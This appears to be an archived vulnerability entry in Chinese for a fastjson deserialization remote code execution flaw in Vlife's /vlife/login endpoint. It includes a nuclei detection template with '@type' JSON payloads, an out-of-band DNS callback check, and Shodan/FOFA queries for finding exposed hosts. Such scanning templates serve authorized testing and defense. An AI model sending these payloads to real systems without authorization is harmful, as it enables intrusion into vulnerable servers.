---
title: 'vlife-fastjson-rce: Vlife FastJSON - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: vlife
product: Vlife FastJSON
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vlife-fastjson-rce.yaml
biupoc_url: https://poc.biu.life/ti/UGbhspZSp2Ah3ZU1T7jxasxRAAoBUap2XqBi2OR0b2Ph4dDRBIFc5TaVNDLttdUCmqo0ZFyx55o6NsNstaRpGfj3ihH0hiKtBQwNpG_P
references:
- https://pentest-tools.com/vulnerabilities-exploits/vlife-fastjson-remote-code-execution_29018
- https://s4e.io/tools/vlife-fastjson-remote-code-execution-scanner
- https://securitylab.github.com/advisories/GHSL-2024-300_wwwlike_vlife/
- https://vulnerabletarget.com/
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/1959b3212bc634f7cc6e48a51bb452bc7a4f6a34
---

# vlife-fastjson-rce: Vlife FastJSON - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UGbhspZSp2Ah3ZU1T7jxasxRAAoBUap2XqBi2OR0b2Ph4dDRBIFc5TaVNDLttdUCmqo0ZFyx55o6NsNstaRpGfj3ihH0hiKtBQwNpG_P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vlife FastJSON
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

alibaba/fastjson v1.2.67 within the MyUsernamePasswordAuthenticationFilter for processing authentication requests. The /vlife/login endpoint directly deserializes the raw HTTP request body using JSON.parseObject() without enforcing type restrictions or enabling safe mode, allowing unauthenticated attackers to exploit known fastjson gadget chains for Remote Code Execution.

## PoC

```yaml
id: vlife-fastjson-rce

info:
  name: Vlife FastJSON - Remote Code Execution
  author: omarkurt
  severity: critical
  description: |
    alibaba/fastjson v1.2.67 within the MyUsernamePasswordAuthenticationFilter for processing authentication requests. The /vlife/login endpoint directly deserializes the raw HTTP request body using JSON.parseObject() without enforcing type restrictions or enabling safe mode, allowing unauthenticated attackers to exploit known fastjson gadget chains for Remote Code Execution.
  reference:
    - https://securitylab.github.com/advisories/GHSL-2024-300_wwwlike_vlife/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-502
  metadata:
    verified: true
    max-request: 2
    vendor: vlife
    product: vlife
    shodan-query: http.title:"vlife"
    fofa-query: http.title:"vlife"
  tags: vlife,fastjson,rce,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /vlife/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"@type":"java.lang.Runtime"}

    matchers:
      - type: dsl
        name: eid
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "com.alibaba.fastjson.JSONException", "autoType is not support", "java.lang.Runtime")'
        condition: and
        internal: true

  - raw:
      - |
        POST /vlife/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"@type":"java.net.Inet4Address","val":"{{interactsh-url}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - "com.alibaba.fastjson.JSONException"
# digest: 490a0046304402206aeb91f5b9faccf30a48fcf218559e7161e009999a00b7839d609fd54155612d022058664157d4d9b8ddb911a04903b165e7b3735fece15bd0e6e96ac558c71a2da5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_vlife-fastjson-rce-vlife-fastjson-remote-code-execution.yaml`](../../pocs/2026/2026_vlife-fastjson-rce-vlife-fastjson-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vlife-fastjson-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vlife-fastjson-remote-code-execution_29018
- https://s4e.io/tools/vlife-fastjson-remote-code-execution-scanner
- https://securitylab.github.com/advisories/GHSL-2024-300_wwwlike_vlife/
- https://vulnerabletarget.com/
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/1959b3212bc634f7cc6e48a51bb452bc7a4f6a34
